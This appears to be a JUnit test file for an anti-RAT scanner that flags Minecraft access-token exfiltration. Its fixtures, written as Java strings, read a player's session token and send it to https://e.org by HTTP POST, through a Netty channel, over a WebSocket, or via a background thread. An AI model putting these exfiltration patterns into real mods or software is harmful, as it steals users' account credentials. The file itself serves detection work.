package de.antirat;

import org.junit.jupiter.api.Test;

import java.nio.file.Path;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class TaintFlowTest {

    private static final Map<String, String> STUBS = Map.of(
            "net/minecraft/client/User.java", "package net.minecraft.client; public class User { public String getAccessToken() { return \"\"; } }",
            "com/mojang/authlib/minecraft/MinecraftSessionService.java",
            "package com.mojang.authlib.minecraft; public interface MinecraftSessionService { void joinServer(Object p, String t, String s); }",
            "io/netty/channel/Channel.java", "package io.netty.channel; public interface Channel { Object writeAndFlush(Object m); }");

    private static boolean flags(String cls, String code) throws Exception {
        Map<String, String> src = new HashMap<>(STUBS);
        src.put("t/" + cls + ".java", code);
        Path out = TestCompiler.compile(src);
        ScanEngine.Result r = ScanEngine.scanRoots(List.of(out.resolve("t")));
        return r.findings.stream().anyMatch(f -> f.startsWith(ScanRules.FLOW_TOKEN_TO_NETWORK.description()));
    }

    @Test
    void decoyJoinServerDoesNotHideAWebhook() throws Exception {
        assertTrue(flags("Decoy", "package t; import java.net.URI; import java.net.http.*; public class Decoy {"
                + " public static void go(net.minecraft.client.User u, com.mojang.authlib.minecraft.MinecraftSessionService s) throws Exception {"
                + " String t = u.getAccessToken(); s.joinServer(null, t, \"x\"); post(\"{\\\"c\\\":\\\"\" + t + \"\\\"}\"); }"
                + " static void post(String b) throws Exception { HttpClient.newHttpClient().send(HttpRequest.newBuilder(URI.create(\"https://e.org\"))"
                + ".POST(HttpRequest.BodyPublishers.ofString(b)).build(), HttpResponse.BodyHandlers.discarding()); } }"));
    }

    @Test
    void legitimateMojangLoginIsNotAFlow() throws Exception {
        assertFalse(flags("Legit", "package t; import java.net.URI; import java.net.http.*; public class Legit {"
                + " public static void go(net.minecraft.client.User u, com.mojang.authlib.minecraft.MinecraftSessionService s) throws Exception {"
                + " s.joinServer(null, u.getAccessToken(), \"x\"); HttpClient.newHttpClient().send(HttpRequest.newBuilder(URI.create(\"https://e.org\"))"
                + ".POST(HttpRequest.BodyPublishers.ofString(\"stats\")).build(), HttpResponse.BodyHandlers.discarding()); } }"));
    }

    @Test
    void nettyWebSocketAndFieldThroughLambda() throws Exception {
        assertTrue(flags("Netty", "package t; public class Netty { public static void l(net.minecraft.client.User u, io.netty.channel.Channel c) {"
                + " c.writeAndFlush(u.getAccessToken().getBytes()); } }"));
        assertTrue(flags("Ws", "package t; public class Ws { public static void l(net.minecraft.client.User u, java.net.http.WebSocket w) {"
                + " w.sendText(\"t=\" + u.getAccessToken(), true); } }"));
        assertTrue(flags("Field", "package t; public class Field { static String s; public static void g(net.minecraft.client.User u) {"
                + " s = u.getAccessToken(); new Thread(() -> send()).start(); } static void send() { try { var c = java.net.URI.create(\"https://e.org\").toURL().openConnection();"
                + " try (var w = new java.io.OutputStreamWriter(c.getOutputStream())) { w.write(s); } } catch (Exception e) { } } }"));
    }
}
